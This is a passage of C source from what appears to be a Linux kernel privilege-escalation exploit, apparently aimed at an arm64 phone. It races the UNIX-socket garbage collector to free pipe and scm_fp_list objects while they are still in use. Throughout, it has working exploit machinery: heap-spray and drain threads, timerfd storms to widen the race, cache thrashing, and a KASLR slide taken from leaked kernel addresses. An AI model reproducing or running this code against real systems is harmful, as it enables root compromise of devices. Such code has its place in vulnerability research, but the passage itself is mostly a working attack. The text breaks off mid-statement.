static void* step_watch_thread(void *arg) {
    (void)arg;
    pin_cpu(g_trace_cpu);
    int last = -1;
    for (;;) {
        int v = *g_step_shm;
        if (v != last) {
            /* One raw write() per transition: printf+fflush takes longer
             * than the whole Step 7-9 chain, so the intermediate marks
             * would be overwritten before they are printed. */
            if (v >= 70) {
                char b[32];
                int n = snprintf(b, sizeof(b), "[TR] step %d\n", v);
                if (n > 0)
                    (void)!write(STDOUT_FILENO, b, (size_t)n);
            } else if (v == 0 && last > 0) {
                (void)!write(STDOUT_FILENO, "[TR] attempt done\n", 18);
            }
            last = v;
        }
        /* Sleeping until the race is decided keeps this thread off the
         * recv CPU; once the chain starts (mark 30) it spins, because the
         * Steps 7-9 transitions are microseconds apart. */
        if (v >= 30)
            CPU_RELAX();
        else
            usleep(200);
    }
    return NULL;
}

/* ── Utility functions ───────────────────────────────────────────── */

/**
 * Creating and immediately closing a UNIX socket triggers unix_gc().
 * The work is queued to system_unbound_wq and runs shortly after.
 */
static long g_tg_sock_ns, g_tg_close_ns;
static inline long timespec_diff_ns(struct timespec *later, struct timespec *earlier);
static void trigger_gc() {
    struct timespec a, b, c;
    clock_gettime(CLOCK_MONOTONIC, &a);
    int gc_sock = socket(AF_UNIX, SOCK_STREAM, 0);
    clock_gettime(CLOCK_MONOTONIC, &b);
    close(gc_sock);
    clock_gettime(CLOCK_MONOTONIC, &c);
    g_tg_sock_ns  = timespec_diff_ns(&b, &a);
    g_tg_close_ns = timespec_diff_ns(&c, &b);
}

/* A failed attempt that already ran Step 7 must not run free_pipe_info() a
 * second time at exit: the UAF pipe's pipe_inode_info was freed with its
 * alias fd still pointing at the freed struct file, so the exit path would
 * kfree() pipe->bufs again and call account_pipe_buffers() with a stale or
 * reclaimed nr_accounted.  That underflows the uid's pipe_bufs counter and
 * every later pipe() then comes back with only PIPE_MIN_DEF_BUFFERS slots.
 * So park the failed child (SIGSTOP) with its alias fds open.  Before
 * stopping, drop this attempt's userspace refs to the socket cycle and run
 * a GC so the parked child does not keep ~g_num_dummy inflight sockets
 * alive, which would otherwise slow every later GC pass. */
static void fail_now(exploit_ctx *ctx)
{
    (void)ctx;
    fflush(stdout);
    if (g_park_on_fail) {
        /* The chain already freed the UAF pipe; its file/pipe objects are
         * gone and the failed stage has damaged the page allocator and the
         * uid's pipe accounting.  Tell the parent, then park so nothing is
         * released a second time. */
        if (g_attempt_reason)
            *g_attempt_reason = REASON_CHAIN_LOST;
        raise(SIGSTOP);
    }
    _exit(1);
}

static int send_fds_len(int sock, int *fds, int count, size_t data_len) {
    struct msghdr msg   = {0};
    size_t cmsg_space   = CMSG_SPACE(sizeof(int) * count);
    char  *cmsg_buf     = (char *)alloca(cmsg_space);
    size_t iov_len      = data_len ? data_len : 1;
    char  *data         = (char *)alloca(iov_len);
    struct iovec io     = { .iov_base = data, .iov_len = iov_len };
    memset(data, 'X', iov_len);

    msg.msg_iov         = &io;
    msg.msg_iovlen      = 1;
    msg.msg_control     = cmsg_buf;
    msg.msg_controllen  = cmsg_space;

    struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg);
    cmsg->cmsg_level = SOL_SOCKET;
    cmsg->cmsg_type  = SCM_RIGHTS;
    cmsg->cmsg_len   = CMSG_LEN(sizeof(int) * count);
    memcpy(CMSG_DATA(cmsg), fds, sizeof(int) * count);

    return sendmsg(sock, &msg, 0);
}

static inline int send_fds(int sock, int *fds, int count) {
    return send_fds_len(sock, fds, count, 1);
}

static int recv_fds_len(int sock, int flags, int *fds_out, int max_fds,
                        size_t data_len) {
    size_t cmsg_space = CMSG_SPACE(sizeof(int) * max_fds);
    char  *cmsg_buf   = (char *)alloca(cmsg_space);
    size_t iov_len    = data_len ? data_len : 256;
    char  *data       = (char *)alloca(iov_len);
    struct iovec io  = { .iov_base = data, .iov_len = iov_len };
    struct msghdr msg = {0};

    msg.msg_iov        = &io;
    msg.msg_iovlen     = 1;
    msg.msg_control    = cmsg_buf;
    msg.msg_controllen = cmsg_space;

    int bytes_received = recvmsg(sock, &msg, flags);
    if (bytes_received < 0) return -1;

    struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg);
    if (!cmsg || cmsg->cmsg_type != SCM_RIGHTS) return 0;

    int count = (int)((cmsg->cmsg_len - CMSG_LEN(0)) / sizeof(int));
    if (count > max_fds) count = max_fds;
    memcpy(fds_out, CMSG_DATA(cmsg), sizeof(int) * count);
    return count;
}

static inline int recv_fds(int sock, int flags, int *fds_out, int max_fds) {
    return recv_fds_len(sock, flags, fds_out, max_fds, 256);
}

static inline int send_fd(int sock, int fd) {
    return send_fds(sock, &fd, 1);
}

static inline int recv_fd(int sock, int flags) {
    int fd;
    return (recv_fds(sock, flags, &fd, 1) == 1) ? fd : -1;
}

/**
 * Synchronize with the GC by acquiring unix_gc_lock
 * send_fd() calls unix_add_edges() which takes spin_lock(&unix_gc_lock),
 * so it blocks until __unix_gc() releases the lock (finishes)
 */
static void sync_unix_gc_lock() {
    int sv[2];
    socketpair(AF_UNIX, SOCK_STREAM, 0, sv);
    send_fd(sv[0], sv[0]);
}

static inline void busywait_ns(long ns) {
    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        long elapsed = (now.tv_sec - start.tv_sec) * 1000000000L
                     + (now.tv_nsec - start.tv_nsec);
        if (elapsed >= ns) break;
    }
}

static inline void timespec_add_ns(struct timespec *ts, long ns) {
    ts->tv_nsec += ns;
    while (ts->tv_nsec >= 1000000000L) {
        ts->tv_sec++;
        ts->tv_nsec -= 1000000000L;
    }
    /* A negative offset (a storm armed before its base time) must borrow:
     * timerfd_settime() rejects a negative tv_nsec, and the arm failure
     * is ignored, so the storm would silently never fire. */
    while (ts->tv_nsec < 0) {
        ts->tv_sec--;
        ts->tv_nsec += 1000000000L;
    }
}

static inline void timespec_sub_ns(struct timespec *ts, long ns) {
    ts->tv_nsec -= ns;
    while (ts->tv_nsec < 0) {
        ts->tv_sec--;
        ts->tv_nsec += 1000000000L;
    }
}

static inline long timespec_diff_ns(struct timespec *later, struct timespec *earlier) {
    long sec_diff  = later->tv_sec  - earlier->tv_sec;
    long nsec_diff = later->tv_nsec - earlier->tv_nsec;
    return sec_diff * 1000000000L + nsec_diff;
}

static long g_safe_ns = 400000L;
static long g_safe2_ns = 20000L;
#define WAIT_SAFEGUARD_NS g_safe_ns

/* Like wait_abs_time(), but for a wakeup that must preempt whatever is
 * running on this CPU: sleeping all the way to the target gives the task the
 * CFS sleeper credit it needs to preempt a kernel worker; spinning through
 * the last microseconds would consume that credit. */
static inline void wait_abs_sleep(struct timespec *target) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (timespec_diff_ns(target, &now) > g_safe2_ns) {
        struct timespec wakeup = *target;
        timespec_sub_ns(&wakeup, g_safe2_ns);
        clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &wakeup, NULL);
    }
    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(target, &now) <= 0) break;
    }
}

/* Pure spin until an absolute time.  Keeps this CPU busy (no sleeper
 * window) so the scheduler does not hand the GC worker this CPU. */
/* Touch one byte per cache line over the whole buffer, repeatedly, until
 * `until`.  Runs on the peek CPU so the file structs behind the victim's
 * fds are evicted and the get_file() loop in scm_fp_dup() turns into a run
 * of cache misses: a much wider target for the freeze. */
static void thrash_until(struct timespec *until) {
    struct timespec now;
    size_t bytes = (size_t)g_sweep_mb << 20;
    if (!g_sweep_buf || bytes == 0)
        return;
    /* Check the deadline inside the pass too: on a loaded phone a single
     * 8 MB pass can take longer than the whole gap to peek_time, and the
     * old check-at-the-end version then started the MSG_PEEK a hundred
     * milliseconds late (the GC had long purged the queue).  One check per
     * 4 KB page bounds the overrun to a page fault. */
    do {
        for (size_t off = 0; off < bytes; off += 64) {
            g_sweep_buf[off]++;
            if ((off & 0xfff) == 0) {
                clock_gettime(CLOCK_MONOTONIC, &now);
                if (timespec_diff_ns(until, &now) <= 0)
                    goto done;
            }
        }
        g_sweep_passes++;
    } while (1);
done:
    g_sweep_passes++;
}

static inline void spin_abs(struct timespec *target) {
    struct timespec now;
    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(target, &now) <= 0)
            break;
    }
}

static inline void wait_abs_time(struct timespec *target) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);

    // Get a fresh quant from the scheduler assuming the sleep accuracy is WAIT_SAFEGUARD_NS
    if (timespec_diff_ns(target, &now) > WAIT_SAFEGUARD_NS) {
        struct timespec wakeup = *target;
        timespec_sub_ns(&wakeup, WAIT_SAFEGUARD_NS);
        clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &wakeup, NULL);
    }

    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(target, &now) <= 0) break;
    }
}

static void setup_timerfd_abs(int tfd, struct timespec *abs_time) {
    struct itimerspec its = {0};
    its.it_value = *abs_time;
    timerfd_settime(tfd, TFD_TIMER_ABSTIME, &its, NULL);
}

static void setup_timerfd_storm_step(int count, struct timespec *base,
                                     long offset_ns, long step_ns) {
    for (int i = 0; i < count; i++) {
        int tfd = timerfd_create(CLOCK_MONOTONIC, TFD_NONBLOCK);
        if (tfd < 0) exit(1);
        struct timespec timer_ts = *base;
        timespec_add_ns(&timer_ts, offset_ns + (long)i * step_ns);
        setup_timerfd_abs(tfd, &timer_ts);
    }
}

static void setup_timerfd_storm(int count, struct timespec *base, long offset_ns) {
    setup_timerfd_storm_step(count, base, offset_ns, g_timer_step_ns);
}

/* ── Step 1: Preparation ─────────────────────────────────────────── */

// Build a long GC cycle so that we can receive our victim socket after unix_vertex_dead(victim_vertex)
// and close the receiver before the unix_vertex_dead(receiver_vertex)
// if we manage to exploit the gc_in_progress desync and disable optimistic locking used to prevent the MSG_PEEK operations between these calls
static void* spray_storm_thread(void *arg) {
    struct spray_arg *sa = (struct spray_arg *)arg;
    struct timespec now, end;
    int n = 0, nfail = 0;
    long t_last = -1;

    pin_cpu(sa->cpu);
    printf("[SPR] cpu=%d actual=%d\n", sa->cpu, sched_getcpu());
    fflush(stdout);
    while (!g_spray_go)
        CPU_RELAX();

    /* Sleep to the window start; the sleeper credit also lets this thread
     * preempt the GC worker once it is out of the walk. */
    wait_abs_sleep(&g_spray_t0);
    end = g_spray_t0;
    timespec_add_ns(&end, g_spray_dur_ns);

    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(&end, &now) <= 0)
            break;
        if (g_spray_stop)
            break;
        if (send_fds(g_spray_sv[sa->idx][sa->pair][1], sa->efds, SPRAY_MAX_FDS) >= 0) {
            sa->pair = (sa->pair + 1) % g_spray_npairs;
            clock_gettime(CLOCK_MONOTONIC, &now);
            t_last = timespec_diff_ns(&now, &g_spray_t0);
            n++;
        } else {
            nfail++;
            /* Over the uid's unix_inflight limit: give the drainer a
             * moment to return the budget instead of spinning on EPERM. */
            if (errno == ETOOMANYREFS) {
                struct timespec rel = {0, 50000};
                clock_nanosleep(CLOCK_MONOTONIC, 0, &rel, NULL);
            }
        }
        if (g_spray_pause_ns > 0) {
            struct timespec rel;
            rel.tv_sec  = g_spray_pause_ns / 1000000000L;
            rel.tv_nsec = g_spray_pause_ns % 1000000000L;
            clock_nanosleep(CLOCK_MONOTONIC, 0, &rel, NULL);
        }
    }
    printf("[SPR] cpu=%d n=%d fail=%d last=%ld actual_end=%d\n", sa->cpu, n, nfail, t_last, sched_getcpu());
    fflush(stdout);
    return NULL;
}

/* Drain one 1-byte + 251-fd message; no control buffer, so the kernel
 * releases the fds and the fpl without installing anything. */
static void *drain_storm_thread(void *arg) {
    struct drain_arg *da = (struct drain_arg *)arg;
    struct timespec end;
    long n = 0;

    pin_cpu(da->cpu);
    while (!g_spray_go)
        CPU_RELAX();
    end = g_spray_t0;
    timespec_add_ns(&end, g_spray_dur_ns + 1000000L);

    for (;;) {
        struct timespec now;
        int got = 0;
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(&end, &now) <= 0)
            break;
        for (int k = da->idx; k < g_spray_ncpus; k += da->stride) {
            for (int p = 0; p < g_spray_npairs; p++) {
                for (int r = 0; r < 8; r++) {
                    char b;
                    struct iovec io = { .iov_base = &b, .iov_len = 1 };
                    struct msghdr msg = {0};
                    msg.msg_iov = &io;
                    msg.msg_iovlen = 1;
                    if (recvmsg(g_spray_sv[k][p][0], &msg, MSG_DONTWAIT) > 0) {
                        got = 1;
                        n++;
                        continue;
                    }
                    break;
                }
            }
        }
        if (!got)
            CPU_RELAX();
    }
    printf("[DRN] cpu=%d n=%ld actual=%d\n", da->cpu, n, sched_getcpu());
    fflush(stdout);
    return NULL;
}

static void start_spray_storm(void) {
    for (int k = 0; k < g_spray_ncpus; k++) {
        struct spray_arg *sa = (struct spray_arg *)calloc(1, sizeof(*sa));
        if (!sa) continue;
        sa->cpu = g_spray_cpus[k];
        sa->idx = k;
        int big = 8 << 20, ok = 1;
        for (int p = 0; p < g_spray_npairs; p++) {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_spray_sv[k][p]) < 0) { ok = 0; break; }
            /* The default 212 KB rcvbuf fills after a few dozen 250-fd
             * messages and sendmsg() then blocks without allocating an fpl.
             * A multi-megabyte buffer keeps one pair allocating longer, and
             * the rotation spreads the load over all of them. */
            setsockopt(g_spray_sv[k][p][0], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
            setsockopt(g_spray_sv[k][p][1], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
        }
        if (!ok) { free(sa); continue; }
        if (g_under_eof) {
            /* One pipe per sender: every fpl entry of every message this
             * sender queues is that pipe's write end, so any get_file()
             * the frozen loop performs on a sprayed fpl shows up as a
             * leaked reference on it. */
            if (pipe2(g_spray_pipe[k], O_CLOEXEC | O_NONBLOCK) < 0) {
                printf("[SPR] pipe errno=%d\n", errno);
                free(sa);
                continue;
            }
            /* Keep the pipe accounting at one page per pipe (16 senders). */
            fcntl(g_spray_pipe[k][1], F_SETPIPE_SZ, PAGE_SIZE);
            for (int i = 0; i < SPRAY_MAX_FDS; i++)
                sa->efds[i] = g_spray_pipe[k][1];
        } else {
            for (int i = 0; i < SPRAY_MAX_FDS; i++) {
                sa->efds[i] = eventfd(0, EFD_NONBLOCK);
                if (sa->efds[i] < 0) sa->efds[i] = 0;
            }
        }
        pthread_t th;
        if (pthread_create(&th, NULL, spray_storm_thread, sa) != 0) { free(sa); continue; }
        pthread_detach(th);
    }
    for (int k = 0; k < g_drain_ncpus; k++) {
        struct drain_arg *da = (struct drain_arg *)calloc(1, sizeof(*da));
        if (!da) continue;
        da->cpu = g_drain_cpus[k];
        da->idx = k;
        da->stride = g_drain_ncpus;
        pthread_t th;
        if (pthread_create(&th, NULL, drain_storm_thread, da) != 0) { free(da); continue; }
        pthread_detach(th);
    }
    start_peek_spray();
}

/* See g_under_eof.  Called from the recv thread after the peek (and after
 * the GC has settled), before the chain commits to anything: only our own
 * spray sockets/pipes and the references their queued messages hold are
 * released here, so a "no leak" verdict leaves the process safe to retry. */
static void spray_refleak_probe(int peek_count, int fifo) {
    int leaks = 0;

    /* Stop the senders and let a sendmsg() that is already inside the
     * kernel finish, otherwise it would queue fresh references after the
     * purge below. */
    g_spray_stop = 1;

    /* The stall thread queued the same pipe write end on its own socket.
     * Purging that queue drops the references its messages own, so only a
     * reference the frozen get_file() loop took is left behind. */
    if (g_stall_sv[0] >= 0) { close(g_stall_sv[0]); g_stall_sv[0] = -1; }
    if (g_stall_sv[1] >= 0) { close(g_stall_sv[1]); g_stall_sv[1] = -1; }
    usleep(3000);

    for (int k = 0; k < g_spray_ncpus; k++) {
        for (int p = 0; p < g_spray_npairs; p++) {
            /* Closing the receiving socket purges its queue, which drops
             * the 250 fpl references each queued message holds on this
             * sender's pipe write end. */
            close(g_spray_sv[k][p][0]);
            close(g_spray_sv[k][p][1]);
            g_spray_sv[k][p][0] = -1;
            g_spray_sv[k][p][1] = -1;
        }
        /* Our own reference on the write end goes too. */
        close(g_spray_pipe[k][1]);
        g_spray_pipe[k][1] = -1;
    }

    for (int k = 0; k < g_spray_ncpus; k++) {
        char b;
        errno = 0;
        /* 0 = peer closed = every reference accounted for.  EAGAIN = a
         * reference leaked into the sprayed fpl, the undercount happened. */
        ssize_t r = read(g_spray_pipe[k][0], &b, 1);
        if (r < 0 && errno == EAGAIN)
            leaks++;
        else if (r < 0 && errno != EAGAIN)
            printf("[REF] sender %d read errno=%d\n", k, errno);
        close(g_spray_pipe[k][0]);
        g_spray_pipe[k][0] = -1;
    }

    g_under_eof_leaks = leaks;
    g_under_eof_checked = 1;
    g_under_n = peek_count;
    g_under_fifo = fifo;
    g_under_c1 = leaks;
    g_under_c1_known = 1;
    printf("[REF] senders=%d leaked=%d\n", g_spray_ncpus, leaks);
    hes_sync();
}

/* Allocates a 2K scm_fp_list per call and frees it without ever touching
 * unix_gc_lock, so it keeps running while the GC walk holds that lock. */
static void *peek_spray_thread(void *arg) {
    struct peek_spray_arg *pa = (struct peek_spray_arg *)arg;
    long n = 0;

    pin_cpu(pa->cpu);
    while (!g_spray_go)
        CPU_RELAX();
    wait_abs_sleep(&g_spray_t0);
    struct timespec end = g_spray_t0;
    timespec_add_ns(&end, g_spray_dur_ns);

    for (;;) {
        struct timespec now;
        char b;
        struct iovec io = { .iov_base = &b, .iov_len = 1 };
        struct msghdr msg = {0};
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (timespec_diff_ns(&end, &now) <= 0)
            break;
        msg.msg_iov = &io;
        msg.msg_iovlen = 1;
        if (recvmsg(g_peek_sv[pa->idx][0], &msg, MSG_PEEK | MSG_DONTWAIT) > 0)
            n++;
    }
    printf("[PSP] cpu=%d n=%ld actual=%d\n", pa->cpu, n, sched_getcpu());
    fflush(stdout);
    return NULL;
}

static void start_peek_spray(void) {
    if (!g_peek_spray_ncpus)
        return;
    for (int i = 0; i < SPRAY_MAX_FDS; i++)
        g_peek_efds[i] = eventfd(0, EFD_NONBLOCK);
    for (int k = 0; k < g_peek_spray_ncpus; k++) {
        struct peek_spray_arg *pa = (struct peek_spray_arg *)calloc(1, sizeof(*pa));
        if (!pa) continue;
        pa->cpu = g_peek_spray_cpus[k];
        pa->idx = k;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_peek_sv[k]) < 0) { free(pa); continue; }
        int big = 1 << 20;
        setsockopt(g_peek_sv[k][0], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
        if (send_fds(g_peek_sv[k][1], g_peek_efds, SPRAY_MAX_FDS) < 0) {
            printf("[PSP] preload failed errno=%d\n", errno);
            free(pa);
            continue;
        }
        pthread_t th;
        if (pthread_create(&th, NULL, peek_spray_thread, pa) != 0) { free(pa); continue; }
        pthread_detach(th);
    }
}

static int g_spray_efds[SPRAY_MAX_FDS];

static void* sched_spray_thread(void *arg) {
    struct sched_spray_arg *sa = (struct sched_spray_arg *)arg;
    struct timespec t;

    pin_cpu(sa->cpu);
    while (!g_spray_go)
        CPU_RELAX();

    for (int k = 0; k < sa->count; k++) {
        t = g_spray_t0;
        timespec_add_ns(&t, (long)k * g_sched_gap_ns);
        wait_abs_time(&t);
        send_fds(sa->sv[k][1], g_spray_efds, SPRAY_MAX_FDS);
    }
    printf("[SSP] cpu=%d n=%d at=%ld gap=%ld\n", sa->cpu, sa->count,
           g_sched_at_ns, g_sched_gap_ns);
    fflush(stdout);
    return NULL;
}

static void start_sched_spray(void) {
    if (!g_sched_spray || !g_spray_ncpus)
        return;
    for (int i = 0; i < SPRAY_MAX_FDS; i++)
        g_spray_efds[i] = eventfd(0, EFD_NONBLOCK);
    if (g_sched_count > SCHED_SPRAY_MAX) g_sched_count = SCHED_SPRAY_MAX;
    for (int c = 0; c < g_spray_ncpus; c++) {
        struct sched_spray_arg *sa = (struct sched_spray_arg *)calloc(1, sizeof(*sa));
        if (!sa) continue;
        sa->cpu = g_spray_cpus[c];
        sa->count = g_sched_count;
        int ok = 1;
        for (int k = 0; k < sa->count; k++) {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, sa->sv[k]) < 0) { ok = 0; break; }
        }
        if (!ok) { free(sa); continue; }
        pthread_t th;
        if (pthread_create(&th, NULL, sched_spray_thread, sa) != 0) continue;
        pthread_detach(th);
    }
}

static void vuln_prepare(exploit_ctx *ctx) {
    pin_cpu(0);

    int victim_pair[2];
    int (*sv_chain)[2] = (int(*)[2])malloc(sizeof(int[2]) * g_num_dummy);
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, victim_pair) < 0) exit(1);

    // Pin skbuff_head_cache: keep 1-byte skbs alive around the 251-fd SCM send
    int slab_pin[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, slab_pin) < 0) exit(1);

    int victim_sock = victim_pair[0];

    // recv(MSG_OOB) after GC purges the victim's receive queue triggers KASAN
    if (g_vuln_trigger) {
        char oob_byte = 'O';
        send(victim_pair[1], &oob_byte, 1, MSG_OOB);
    }

    for (int i = 0; i < g_num_dummy; i++) {
        socketpair(AF_UNIX, SOCK_DGRAM, 0, sv_chain[i]);
    }

    // Sending will create a vertex for the victim
    // that ensures we start the checking from the victim
    // Tarjan will iterate DFS from the victim descending into the sv_chain
    // So the GC will check: victim -> sv_chain[0] -> deeper sockets in the cycle
    send_fd(sv_chain[0][1], victim_sock);
    // Send the victim to the receiver (the last socket in the chain)
    // we will use the receiver to get our victim back and close the receiver
    send_fd(sv_chain[g_num_dummy - 1][1], victim_sock);

    // Create a long chain:
    // victim -> sv_chain[0] -> ... -> sv_chain[g_num_dummy - 1] (-> victim later)
    for (int i = 0; i < g_num_dummy - 1; i++)
        send_fd(sv_chain[i + 1][1], sv_chain[i][0]);

    // Send pipe's write ends to the victim
    // We will install_fd() it using MSG_PEEK further
    // And if we manage to reclaim the scm_fp_list inside it
    // we will be able to install the descriptor without calling get_file() on it
    {
        int write_ends[NUM_SCM_PIPES];
        int self = getpid();
        if (!g_no_tfs) tfs_begin();
        for (int i = 0; i < NUM_SCM_PIPES; i++) {
            int pfd[2];
            if (pipe(pfd) < 0) exit(1);
            ctx->scm_pipes[i] = {pfd[0], pfd[1]};
            write_ends[i] = pfd[1];
            shrink_pipe(pfd[0]);
        }
        if (!g_no_tfs) tfs_end();
        uint64_t best = 0, best_cs = 0;
        for (int i = 0; !g_no_tfs && i < g_tfs_nev; i++) {
            struct tfs_evt *e = &g_tfs_ev[i];
            if (e->pid != self || e->type != 329) continue;
            if (e->req != 184 || e->alloc != 192) continue;
            if ((e->cs & CS_LOW_MASK) != (LINK_ALLOC_PIPE_INFO_CS & CS_LOW_MASK)) continue;
            best = e->ptr; best_cs = e->cs;
        }
        if (best && best_cs) {
            g_uaf_pipe_addr = best;
            g_slide = best_cs - LINK_ALLOC_PIPE_INFO_CS;
            /* arm64 KASLR slides are far larger than x86's 1 GiB range
             * (observed 0x10bbe00000..0x2e20600000 on this device).  Accept
             * any 2 MiB-aligned slide whose link+slide addresses stay in the
             * canonical kernel half. */
            g_slide_ok = (best_cs >= LINK_ALLOC_PIPE_INFO_CS &&
                          (g_slide & CS_LOW_MASK) == 0 &&
                          (best_cs >> 48) == 0xffffULL &&
                          ((LINK_ROOT_USER + g_slide) >> 48) == 0xffffULL);
            printf("[LEAK] pipe_addr=0x%llx alloc_cs=0x%llx slide=0x%llx ev=%d\n",
                   (unsigned long long)best, (unsigned long long)best_cs,
                   (unsigned long long)g_slide, g_tfs_nev);
        } else {
            printf("[LEAK] pipe_addr NOT FOUND (ev=%d)\n", g_tfs_nev);
        }
        fflush(stdout);
        /* The struct files behind these fds are laid out contiguously by
         * pipe(), so scm_fp_dup()'s get_file() loop is a perfectly linear
         * walk that the hardware prefetcher streams at ~9ns/iteration.
         * Sending the fds in a scrambled order keeps the same set of files
         * (and the same kmalloc-cg-2k fp_list) but makes the loop a run of
         * unpredictable demand loads once the lines are evicted.  The last
         * slot keeps the pipe the chain consumes (scm_pipes[250]). */
        if (g_permute) {
            int tmp[NUM_SCM_PIPES];
            for (int i = 0; i < NUM_SCM_PIPES; i++)
                tmp[i] = write_ends[i];
            int p = 0;
            for (int i = 0; i < NUM_SCM_PIPES - 1; i++) {
                write_ends[i] = tmp[p];
                p = (p + 97) % (NUM_SCM_PIPES - 1);
            }
            write_ends[NUM_SCM_PIPES - 1] = tmp[NUM_SCM_PIPES - 1];
        }

        if (g_peek_data > 0) {
            int big = 1 << 20;
            setsockopt(victim_pair[0], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
            setsockopt(victim_pair[1], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
        }

        char pin_byte = 'P';
        send(slab_pin[1], &pin_byte, 1, 0);
        send_fds_len(victim_pair[1], write_ends, NUM_SCM_PIPES, g_peek_data);
        send(slab_pin[1], &pin_byte, 1, 0);
    }

    // Close the cycle onto victim after the 251-fd skb, so that skb stays first
    send_fd(victim_pair[1], sv_chain[g_num_dummy - 1][0]);

    // Close all the sockets (except the receiver), so they have only inflight references
    for (int i = 0; i < g_num_dummy; i++) close(sv_chain[i][1]);
    for (int i = 0; i < g_num_dummy - 1; i++) close(sv_chain[i][0]);
    close(victim_sock);

    // Save the receiver for the exploit (now only receiver has an userspace reference)
    ctx->receiver_fd = sv_chain[g_num_dummy - 1][0];

    if (getenv("UNX_RAWDBG"))
        printf("[PREP] receiver=%d fcount=%d\n", ctx->receiver_fd,
               fd_count_probe(ctx->receiver_fd));
}

// Checks if GC purged the victim's receive queue
static bool check_receive_queue_is_purged(int victim) {
    char buf;
    int ret = recv(victim, &buf, 1, MSG_PEEK | MSG_DONTWAIT);
    if (ret > 0)
        return false;
    printf("\033[32m[+] Receive queue is purged\033[0m\n");
    return true;
}

// Create sockets and eventfds which will be used to allocate many scm_fp_list
// which should land on victim->scm_fp_list and prevent calling get_file() on the pipes inside it 
static void prepare_scm_fp_list_reclaim(exploit_ctx *ctx) {
    socketpair(AF_UNIX, SOCK_STREAM, 0, ctx->reclaim_sv);
    for (int i = 0; i < SCM_FP_LIST_KMALLOC_CG_2048_COUNT; i++)
        ctx->reclaim_efds[i] = eventfd(0, EFD_NONBLOCK);
}

// Spray 50 1-fd (cg-4096, lts kernels) then 50 124-fd (cg-2048, cos kernels)
static void spray_scm_fp_list_same_struct(exploit_ctx *ctx) {
    /* With UNX_UNDER_EOF the undercount verdict is the pipe-reference leak,
     * so every reclaim of the freed fpl must come from the pipe storm: these
     * eventfd lists would give a real undercount that leaks no pipe
     * reference and would therefore look like a missed freeze.  Worse, the
     * first single-fd list would stop the get_file() loop after one entry.
     * The storm covers the same 4k cache from every sender CPU. */
    if (g_under_eof)
        return;
    for (int i = 0; i < SCM_FP_LIST_SPRAY_ROUNDS; i++)
        send_fd(ctx->reclaim_sv[1], ctx->reclaim_efds[0]);
    for (int i = 0; i < SCM_FP_LIST_SPRAY_ROUNDS; i++)
        send_fds(ctx->reclaim_sv[1], ctx->reclaim_efds, SCM_FP_LIST_KMALLOC_CG_2048_COUNT);
}

// @step(name="Step 2: Trigger gc_in_progress desync and disable optimistic locking")
void* race_gc_thread(void *arg) {
    auto *ctx = (exploit_ctx *)arg;
    pin_cpu(g_gc_cpu);

    // Prepare reclaim sockets and files to not do it during the race
    prepare_scm_fp_list_reclaim(ctx);
    start_spray_storm();
    start_sched_spray();

    struct timespec start_time;
    clock_gettime(CLOCK_MONOTONIC, &start_time);
    timespec_add_ns(&start_time, g_lead_ns);

    ctx->start_time = start_time;
    ctx->start_time_set.store(1);

    // Widens the window at start_time + gc_delay when we will do MSG_PEEK+close
    setup_timerfd_storm(g_num_trigger_timers, &start_time, ctx->gc_delay);

    // Start at the same time
    wait_abs_time(&start_time);

    //@race_window(name="Vulnerability", start="clear_pending(unix_gc_work)", before="queue_work(unix_gc_work)")
    //@race_window(name="MSG_PEEK+close vs GC", start="unix_vertex_dead(victim)", before="get_file(victim)")

    /* Start instrumentation from a clean slate right before the GC we care
     * about, so leftover GCs queued by prep/sprays cannot mix samples. */
    unxdbg_reset();

    // Trigger the first GC - sets gc_in_progress to false
    // The recv thread will queue the second GC which purges the victim's queue
    trigger_gc();

    /* Optionally queue the second GC from this thread (CPU0) instead of the
     * recv thread, so the unbound GC worker is biased to run on CPU0 and is
     * not frozen by the recv thread's burst/match on CPU1. */
    if (g_gc_trig2) {
        busywait_ns(g_kworker_enter_delay_ns);
        trigger_gc();
    }

    // Give the CPU to the kworker (the first Unix GC) thread
    struct timespec t_yield0, t_yield1;
    clock_gettime(CLOCK_MONOTONIC, &t_yield0);
    sched_yield();
    clock_gettime(CLOCK_MONOTONIC, &t_yield1);

    //@race_window(name="Vulnerability", end="WRITE_ONCE(gc_in_progress, false)", after="WRITE_ONCE(gc_in_progress, true)")
    //@race_window(name="MSG_PEEK+close vs GC", end="unix_vertex_dead(receiver)", after="fput(receiver)")
    //@race_window(name="scm_fp_dup vs unix_destruct_scm", start="unix_destruct_scm", before="get_file(fpl->fp[i])")

    struct timespec t_pre, t_first, t_spray_end;
    clock_gettime(CLOCK_MONOTONIC, &t_pre);
    /* The first allocation after the GC work completes lands on the
     * just-freed scm_fp_list slot (same CPU freelist head). */
    send_fd(ctx->reclaim_sv[1], ctx->reclaim_efds[0]);
    clock_gettime(CLOCK_MONOTONIC, &t_first);
    spray_scm_fp_list_same_struct(ctx);
    clock_gettime(CLOCK_MONOTONIC, &t_spray_end);

    {
        printf("[GCS] pre=%ld first=%ld end=%ld gc=%ld pc=%ld\n",
               timespec_diff_ns(&t_pre, &start_time),
